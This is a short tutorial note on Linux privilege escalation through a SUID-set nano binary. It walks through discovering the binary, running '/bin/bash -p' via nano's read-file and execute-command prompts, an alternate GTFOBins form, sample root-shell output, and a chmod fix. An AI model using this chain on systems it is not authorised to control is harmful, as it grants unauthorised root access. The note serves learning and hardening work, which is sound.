# SUID PrivEsc: nano

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep nano
```

Expected output:

```text
/usr/bin/nano
```

# 2. Exploitation
the exploit/abuse command chain:

```bash
nano
```

Inside nano, use the key sequence:

```text
Ctrl+R
Ctrl+X
/bin/bash -p
(If the shell output is swallowed by nano, use the GTFOBins variant: reset; sh 1>&0 2>&0)
```

command output:

NO DIRECT SHELL! NANO EXECUTES THE COMMAND THROUGH ITS OWN PROMPT:

```bash
normalwww-datashell:/$ nano      <-- opens editor running as root

[ Ctrl+R ]  File to Read:      <-- opens read-file prompt

[ Ctrl+X ]  Command to Execute: /bin/bash -p      <-- runs shell as root

rootshell# whoami             <-- shell change

root

rootshell#
```

# 3. Why it works
Breaking down the chain: nano → Ctrl+R → Ctrl+X → /bin/bash -p

+ nano -> Because the binary has the SUID bit set, it runs with root privileges (EUID=0).

+ Ctrl+R -> Opens the "File to Read" prompt inside nano.

+ Ctrl+X -> Inside that prompt it opens nano's "Execute Command" dialog. (Note: Ctrl+X alone in nano normally means Exit - only inside the Read-File prompt does it turn into Execute Command.)

+ /bin/bash -p -> Spawns a shell as a child of SUID nano. Because the parent has EUID=0, the shell inherits it; -p tells bash to preserve EUID=0 instead of dropping privileges back to the real user.

+ reset; sh 1>&0 2>&0 -> The alternative GTFOBins form: 1>&0 2>&0 redirects stdout/stderr back to the terminal, since nano's command executor can swallow the shell's output.

# 4. Mitigation (How to fix it)
Remove the SUID bit:

```bash
chmod u-s /usr/bin/nano
```
